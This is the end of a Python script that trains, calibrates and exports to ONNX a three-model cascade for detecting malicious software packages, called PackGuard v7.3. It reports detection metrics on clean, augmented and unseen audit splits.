    fast_tok.no_padding()

    dev_val_pkgs = [json.loads(l) for l in (ds_dir / "dev_val_packages.jsonl").open("r", encoding="utf-8") if l.strip()]
    mil_bags = [json.loads(l) for l in (ds_dir / "train_packages_mil.jsonl").open("r", encoding="utf-8") if l.strip()]

    aug_bundle = build_or_load_aug_cache(
        ckpt_dir / "aug_cache_v7_3_v2.pt", mil_bags, dev_val_pkgs, common_mod, fast_tok, seed=args.seed
    )
    aug_items = aug_bundle["aug_items"]
    dev_val_clean = aug_bundle["dev_val_clean"]
    dev_val_aug = aug_bundle["dev_val_aug"]

    dev_clean_ids: List[List[int]] = []
    dev_clean_spans: List[Tuple[int, int]] = []
    for p in dev_val_clean:
        s = len(dev_clean_ids)
        for w in p["windows"]:
            dev_clean_ids.append(fast_tok.encode(w).ids[:512])
        dev_clean_spans.append((s, len(dev_clean_ids)))

    t_cache = torch.load(str(v71_ckpt / "teacher_cache_v7_1.pt"), map_location="cpu")
    teacher_logits = np.asarray(t_cache["teacher_logits"], dtype=np.float32)
    train_ids = list(t_cache["train_ids"])
    train_labels = list(t_cache["train_labels"])
    train_tactics = list(t_cache["train_tactics"])
    train_pkg_types = list(t_cache["train_pkg_types"])
    del t_cache; gc.collect()

    # Precompute frozen clean consistency targets
    beast_cons = _compute_consistency_targets(v72_ckpt / "beast_v7_2.pt", aug_items, pad_id, device, batch_size=192)
    titan_cons = _compute_consistency_targets(v72_ckpt / "titan_v7_2.pt", aug_items, pad_id, device, batch_size=96)

    round_reports: Dict[str, Any] = {}

    # Stage A: Beast-Verifier DoRA + rsLoRA (fresh from beast_v7_2.pt)
    beast_v73_p = ckpt_dir / "beast_v7_3_v2.pt"
    beast_logits_p = ckpt_dir / "beast_logits_v7_3_v2.npy"
    if beast_v73_p.is_file() and beast_logits_p.is_file():
        b_ck = torch.load(str(beast_v73_p), map_location="cpu")
        beast = PackGuardFusedRoPEModel(**b_ck["config"])
        beast.load_state_dict(b_ck["model_state_dict"], strict=False)
        beast_logits = np.load(str(beast_logits_p))
    else:
        print("\n=== STAGE A: Upgrading Beast-Verifier (`beast_v7_2.pt` -> `beast_v7_3_v2.pt`) ===", flush=True)
        b_ck = torch.load(str(v72_ckpt / "beast_v7_2.pt"), map_location="cpu")
        beast = PackGuardFusedRoPEModel(**b_ck["config"])
        beast.load_state_dict(b_ck["model_state_dict"], strict=False)
        beast = beast.to(device)
        beast, rep_b, acc_b = _run_v73_dora_round(
            beast, aug_items, beast_cons, train_ids, train_labels, train_tactics, train_pkg_types, teacher_logits,
            dev_val_clean, dev_clean_ids, dev_clean_spans, dev_val_aug, fast_tok, pad_id, device,
            "Beast-v7.3-v2", ckpt_dir / "dora_beast_v73_v2", lora_r=64, lr=5e-5, epochs=2, fp_weight=1.35, fn_weight=1.65,
            try_dora=True, batch_size=128, target_specificity=args.target_specificity,
            min_mal_aug_rec=0.88, max_t2_fpr=0.25, min_hook_rec=0.95,
        )
        round_reports["beast"] = {"accepted": acc_b, **rep_b}
        beast_logits = predict_ids_pytorch(beast, train_ids, pad_id, device, batch_size=192, is_hf_model=False)
        torch.save({"model_state_dict": beast.state_dict(), "config": beast.config_dict}, beast_v73_p)
        np.save(str(beast_logits_p), np.asarray(beast_logits, dtype=np.float32))
    beast_cpu = beast.cpu(); torch.cuda.empty_cache()

    # Stage B: Reuse existing scout_v7_3.pt if already trained
    scout_v73_p = ckpt_dir / "scout_v7_3.pt"
    if scout_v73_p.is_file():
        s_ck = torch.load(str(scout_v73_p), map_location="cpu")
        scout = PackGuardFusedRoPEModel(**s_ck["config"])
        scout.load_state_dict(s_ck["model_state_dict"], strict=False)
        print(f"\n=== STAGE B: Reusing `{scout_v73_p}` ===", flush=True)
    else:
        print("\n=== STAGE B: Upgrading Nano-Scout (`scout_v7_2.pt` -> `scout_v7_3.pt`) ===", flush=True)
        s_ck = torch.load(str(v72_ckpt / "scout_v7_2.pt"), map_location="cpu")
        scout = PackGuardFusedRoPEModel(**s_ck["config"])
        scout.load_state_dict(s_ck["model_state_dict"], strict=False)
        scout = scout.to(device)
        ens_logits = 0.5 * teacher_logits + 0.5 * beast_logits
        scout, rep_s, acc_s = _run_v73_dora_round(
            scout, aug_items, beast_cons, train_ids, train_labels, train_tactics, train_pkg_types, ens_logits,
            dev_val_clean, dev_clean_ids, dev_clean_spans, dev_val_aug, fast_tok, pad_id, device,
            "Scout-v7.3", ckpt_dir / "dora_scout_v73", lora_r=64, lr=8e-5, epochs=2, fp_weight=1.25, fn_weight=1.70,
            try_dora=True, batch_size=224, target_specificity=0.985,
        )
        round_reports["scout"] = {"accepted": acc_s, **rep_s}
        torch.save({"model_state_dict": scout.state_dict(), "config": scout.config_dict}, scout_v73_p)
    scout_cpu = scout.cpu(); torch.cuda.empty_cache()

    # Stage C: Titan-Judge rsLoRA (fresh from titan_v7_2.pt, 1 epoch + Beast Residual Mining + recall guard)
    titan_v73_p = ckpt_dir / "titan_v7_3_v2.pt"
    if titan_v73_p.is_file():
        t_ck = torch.load(str(titan_v73_p), map_location="cpu")
        titan = PackGuardFusedRoPEModel(**t_ck["config"])
        titan.load_state_dict(t_ck["model_state_dict"], strict=False)
    else:
        print("\n=== STAGE C: Upgrading Titan-Judge (`titan_v7_2.pt` -> `titan_v7_3_v2.pt`) with Beast Residual Mining ===", flush=True)
        b_tmp = PackGuardFusedRoPEModel(**beast_cpu.config_dict).to(device)
        b_tmp.load_state_dict(beast_cpu.state_dict(), strict=False)
        aug_b_logits = predict_ids_pytorch(b_tmp, [it["ids"] for it in aug_items], pad_id, device, batch_size=256, is_hf_model=False)
        aug_b_probs = _logits_to_pos_probs(aug_b_logits)
        titan_aug_w = []
        res_boost_cnt = 0
        for it, bp in zip(aug_items, aug_b_probs):
            w0 = float(it["weight"])
            lbl = int(it["label"])
            uncertain_or_wrong = (0.15 <= bp <= 0.85) or (lbl == 1 and bp < 0.50) or (lbl == 0 and bp >= 0.50)
            if uncertain_or_wrong:
                titan_aug_w.append(min(4.5, w0 * 2.0))
                res_boost_cnt += 1
            else:
                titan_aug_w.append(w0)
        del b_tmp; torch.cuda.empty_cache()
        print(f"  [Beast Residual Mining] Boosted 2x weight on {res_boost_cnt}/{len(aug_items)} uncertain/missed aug windows.", flush=True)

        t_ck = torch.load(str(v72_ckpt / "titan_v7_2.pt"), map_location="cpu")
        titan = PackGuardFusedRoPEModel(**t_ck["config"])
        titan.load_state_dict(t_ck["model_state_dict"], strict=False)
        titan = titan.to(device)
        titan, rep_t, acc_t = _run_v73_dora_round(
            titan, aug_items, titan_cons, train_ids, train_labels, train_tactics, train_pkg_types, teacher_logits,
            dev_val_clean, dev_clean_ids, dev_clean_spans, dev_val_aug, fast_tok, pad_id, device,
            "Titan-v7.3-v2", ckpt_dir / "rslora_titan_v73_v2", lora_r=64, lr=4.5e-5, epochs=1, fp_weight=1.30, fn_weight=1.70,
            try_dora=False, batch_size=48, target_specificity=args.target_specificity,
            aug_weights_override=titan_aug_w, residual_logits=beast_logits,
            min_mal_aug_rec=0.88, max_t2_fpr=0.25, min_hook_rec=0.95,
        )
        round_reports["titan"] = {"accepted": acc_t, **rep_t}
        torch.save({"model_state_dict": titan.state_dict(), "config": titan.config_dict}, titan_v73_p)
    titan_cpu = titan.cpu(); torch.cuda.empty_cache()

    # Stage D: Export ONNX
    print("\n=== STAGE D: Exporting 3 INT8 ONNX Models (Scout + Beast + Titan) ===", flush=True)
    scout_info = export_int8_onnx_model(scout_cpu, model_int8_dir / "packguard_v7_3_scout_int8.onnx", export_mode="triple_scout")
    beast_info = export_int8_onnx_model(beast_cpu, model_int8_dir / "packguard_v7_3_beast_int8.onnx", export_mode="quad")
    titan_info = export_int8_onnx_model(titan_cpu, model_int8_dir / "packguard_v7_3_titan_int8.onnx", export_mode="quad")
    print(f"  ONNX Sizes: scout={scout_info['size_mb']} MB | beast={beast_info['size_mb']} MB | titan={titan_info['size_mb']} MB", flush=True)
    del scout_cpu, beast_cpu, titan_cpu; gc.collect()

    from stage2_filter import PackGuardStage2Model

    # Stage E: Hard-Negative Prototype Bank + OOF MIL + Tight 3-Tier Calibration
    cal_payload = build_v73_banks_and_calibrate(
        out_model_dir=model_int8_dir,
        mil_bags=mil_bags,
        aug_items=aug_items,
        dev_val_clean=dev_val_clean,
        dev_val_aug=dev_val_aug,
        beast_ckpt_path=beast_v73_p,
        titan_ckpt_path=titan_v73_p,
        device=device,
        target_specificity=args.target_specificity,
    )
    cal_payload["scout_onnx"] = scout_info
    cal_payload["beast_onnx"] = beast_info
    cal_payload["titan_onnx"] = titan_info
    (model_int8_dir / "best_threshold.json").write_text(json.dumps(cal_payload, indent=2), encoding="utf-8")

    live_cascade = PackGuardStage2Model(model_dir=model_int8_dir, threads=min(16, os.cpu_count() or 12), enable_cache=False)
    for split_name, pkgs in [
        ("dev_val_clean", dev_val_clean),
        ("dev_val_aug", dev_val_aug),
        ("fresh_unseen_audit", [json.loads(l) for l in (ds_dir / "fresh_unseen_audit.jsonl").open("r", encoding="utf-8") if l.strip()]),
    ]:
        verdicts = live_cascade.predict_records_batch_with_raw(pkgs, batch_size=32)
        yt = np.array([int(p["label"]) for p in pkgs], dtype=np.int64)
        ys = np.array([pr for _, pr, _, _ in verdicts], dtype=np.float64)
        if np.any(yt == 1) and np.any(yt == 0):
            m = evaluate_metrics_at_threshold(yt, ys, live_cascade.threshold)
            print(f"[LIVE 3-TIER {split_name}] AUC={m['roc_auc']:.5f} | Recall={m['recall']*100:.2f}% | Spec={m['benign_specificity']*100:.2f}% (FP={m['fp']})", flush=True)
            if split_name == "dev_val_aug":
                for tg in ("t2_ben", "ox_ben", "b64_ben", "hex_ben", "stub_ben", "hook_ben", "t2_mal", "b64_mal", "hex_mal", "split_mal", "hook_mal"):
                    sub = [ys[i] for i, p in enumerate(pkgs) if str(p.get("tag", "")).startswith(tg)]
                    if sub:
                        rate = float(np.mean([x >= live_cascade.threshold for x in sub])) * 100.0
                        print(f"    dev_val_aug[{tg:<9}] rate={rate:.2f}% (n={len(sub)})", flush=True)
        else:
            fp_cnt = int(np.sum(ys >= live_cascade.threshold))
            print(f"[LIVE 3-TIER {split_name}] Benign Spec={(len(pkgs)-fp_cnt)/max(1,len(pkgs))*100:.2f}% (FP={fp_cnt}/{len(pkgs)})", flush=True)

    (out_dir / "training_report.json").write_text(
        json.dumps({
            "version": "v7.3",
            "completed_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "round_reports": round_reports,
            "scout": scout_info,
            "beast": beast_info,
            "titan": titan_info,
            "calibration": cal_payload,
        }, indent=2),
        encoding="utf-8",
    )
    print("\n[PackGuard v7.3] TRAINING + CALIBRATION + ONNX EXPORT COMPLETE!", flush=True)


if __name__ == "__main__":
    main()
